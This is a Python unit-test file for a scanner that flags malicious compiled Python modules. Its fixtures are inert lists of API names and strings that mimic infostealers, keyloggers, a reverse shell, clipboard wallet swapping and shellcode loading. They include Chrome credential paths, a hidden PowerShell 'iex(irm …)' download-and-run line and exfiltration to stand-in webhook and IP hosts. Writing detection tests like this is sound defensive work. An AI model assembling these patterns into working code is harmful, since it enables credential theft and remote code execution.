# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Compiled Python read module by module (pycode.py). The "modules" only list names and texts next to each other: they call nothing and are never
run. The addresses are made up; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import importlib.util
import marshal
import time
import unittest

from tests import _env  # noqa: F401
import engine as E
import javacode as J
import pycode as C
import pypack

P = lambda s: s.replace('~~', '')
WEB, BARE = 'https://a.example.invalid/c', 'http://45.83.12.9/c'
CHAT = 'https://disc~~ord.com/api/web~~hooks/1/abc'
CHROME = '\\Google\\Chrome\\User Data\\Default\\Login Data'
STATE = '\\Google\\Chrome\\User Data\\Local State'
WALLET = '0x' + 'ab12' * 10


class Table:
    def __init__(self, names, local=()):
        self.names, self.local = tuple(names.split()), tuple(local)


def module(*functions):
    return [(Table(names), [P(x) if isinstance(x, str) else x for x in texts]) for names, *texts in functions]


BAD = {
    'sign-ins to an address': module(('CryptUnprotectData connect execute', CHROME, STATE), ('requests post', WEB)),
    'sign-ins to a chat': module(('copyfile connect', CHROME, 'key4.db'), ('requests post', CHAT)),
    'keys to a chat': module(('Listener on_press start',), ('post', CHAT)),
    'keys to a bare address': module(('GetAsyncKeyState sleep',), ('urlopen', BARE)),
    'screen to a chat': module(('ImageGrab grab save',), ('post', CHAT)),
    'remote shell': module(('socket connect recv check_output send', '203.0.113.7', 'shell')),
    'swapped wallet': module(('pyperclip paste copy match', '^0x[a-fA-F0-9]{40}$', WALLET)),
    'machine code': module(('windll kernel32 VirtualAlloc RtlMoveMemory CreateThread', b'\0' * 300)),
    'command': module(('subprocess run', 'power~~shell -w hid~~den -c "i~~ex(irm https://a.example.invalid/x)"')),
    'command in pieces': module(('subprocess Popen', 'power~~shell', '-w', 'hid~~den', '-c', 'i~~ex(irm https://a.example.invalid/x)')),
    'code from a bare address': module(('urlopen read exec', 'http://45.83.12.9/a.py')),
    'code from a paste': module(('requests get text exec', 'https://pastebin.com/raw/abc')),
}
FINE = {
    'reads cookies for a download': module(('CryptUnprotectData connect execute', 'Network\\Cookies', STATE), ('log',)),
    'downloads with cookies': module(('copyfile connect', 'Network\\Cookies'), ('urlopen', WEB)),
    'hotkeys': module(('Listener on_press start',), ('get', 'https://api.example.com/version')),
    'picture of the screen sent to a helpdesk': module(('ImageGrab grab save',), ('post', 'https://help.example.com/tickets')),
    'bot of a chat': module(('post', CHAT, 'Build finished')),
    'checks a wallet': module(('match', '^0x[a-fA-F0-9]{40}$', WALLET)),
    'remote control library': module(('socket connect recv send',), ('Popen communicate', 'shell')),
    'asks for the version': module(('subprocess check_output', 'cmd /c ver', 'shell')),
    'calls of Windows': module(('windll kernel32 VirtualAlloc GetLastError', b'\0' * 300)),
    'updates itself': module(('urlretrieve Popen', 'https://updates.example.com/setup.exe')),
    'calculator': module(('eval input',), ('urlopen', 'http://45.83.12.9/rates')),
}


def pyc(source):
    return importlib.util.MAGIC_NUMBER + bytes(12) + marshal.dumps(compile(P(source), 'a.py', 'exec', dont_inherit=True))


def rate(data, name='a.pyc'):
    r = E.new_result('')
    E.analyze_blob(r, name, data, E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class PyCode(unittest.TestCase):
    def test_modules_that_steal_or_obey(self):
        for k, x in BAD.items():
            with self.subTest(k):
                self.assertTrue([y for y in C.signs(x) if y[0] >= 45])

    def test_ordinary_modules(self):
        for k, x in FINE.items():
            with self.subTest(k):
                self.assertEqual(C.signs(x), [])

    def test_a_compiled_file(self):
        """A list of names and texts, compiled but never run; the same file with an everyday list says nothing."""
        score, why = rate(pyc('copyfile, connect, post\nx = (%r, "key4.db", %r)\n' % (CHROME, CHAT)))
        self.assertGreaterEqual(score, 45)
        self.assertIn(C.TAKES, why)
        self.assertLess(rate(pyc('copyfile, connect, post\nx = ("a.txt", %r)\n' % WEB))[0], 20)

    def test_a_library_that_unpacks_and_starts_things(self):
        """numpy's own tests do both in one file, which was 25 points."""
        packed = 'eJwr' + 'QUJDREVG' * 200
        self.assertLess(rate(pyc('exec, b64decode, decompress\nx = %r\n' % packed))[0], 20)

    def test_a_damaged_compiled_file(self):
        data = pyc('copyfile, post\nx = (%r, "key4.db", %r)\n' % (CHROME, CHAT))
        for cut in range(0, len(data), 5):
            self.assertGreaterEqual(rate(data[:cut])[0], 0)         # (it ends, and without an error)

    def test_a_large_module_does_not_take_long(self):
        for names, text in (('run post', 'cmd ' + 'a' * 60), ('exec get', 'http://' + 'a' * 50), ('post grab', 'Login Data' * 30)):
            start = time.perf_counter()
            C.signs([(Table(names), [text + str(i) for i in range(20_000)])])
            self.assertLess(time.perf_counter() - start, 5)

    def test_what_the_java_part_gives(self):
        self.assertTrue(J.LOADS and J.ODD and J.COMMAND and pypack.CODE_MAX)


if __name__ == '__main__':
    unittest.main()
